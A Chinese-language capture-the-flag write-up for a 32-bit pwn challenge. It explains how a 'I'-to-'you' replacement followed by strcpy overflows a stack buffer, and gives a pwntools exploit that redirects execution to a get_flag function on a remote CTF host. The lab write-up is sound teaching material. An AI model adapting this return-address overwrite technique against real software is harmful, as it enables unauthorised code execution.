---
tags:
  - backdoor
  - 缓冲区溢出
  - 无防护
  - 32位
---


![Pasted image 20251228173345.png](<../pictures/Pasted image 20251228173345.png>)
- 首先映入眼帘的是这些函数，先看main，发现main中引用了vuln，直接看vuln函数。
![Pasted image 20251228173516.png](<../pictures/Pasted image 20251228173516.png>)
很复杂

> [!TIP]
这里有很多诸如std之类的，这其实是IDA反编译C++代码导致的，不过在其中加上运行后不难发现，虽然fgets保证了这里不存在栈溢出，但是后面的strcpy函数会造成缓冲区溢出

> [!IMPORTANT]
`strcpy`因为不会检查目标缓冲区大小，所以当复制的内容大于目标缓冲区时，会发生溢出。但是**strncpy**不会导致这个问题
虽然fgets确保了安全，但是由于replace函数会处理输入内容，而且会将`I`替换为`you`。这就给出了可以让输出字符串更大的漏洞点。
{这是典型的二次处理导致的漏洞}

知道了漏洞点，一切就好办了

---
首先s到ebp的距离为0x3C，也就是60字节，而我们的目标是输入若干个 I ，使其被替换为 you 。由于三倍关系，所以应当输入 60 // 3 = 20 个 I 。然后由于是32位程序
![Pasted image 20251228174808.png](<../pictures/Pasted image 20251228174808.png>)
所以再加上个 p32(0xdeadbeaf) 即可覆盖ebp，再观察 程序 的栈结构，发现eip就在ebp附近，所以把eip修改为程序中的 get_flag 函数即可。
下面是exp
```python
from pwn import *

context(arch='i386', os='linux')
context.log_level = 'debug'

p = process('./pwn')
p = remote('node5.buuoj.cn', 26772)
#gdb.attach(p, 'b *0x080492CB')

# p.recvuntil(b'Tell me something about yourself: ')

# print('45454')

payload = b'I' * (60//3) + p32(0xdeadbeaf) + p32(0x08048F0D)

p.sendline(payload)
p.recv()

p.interactive()
```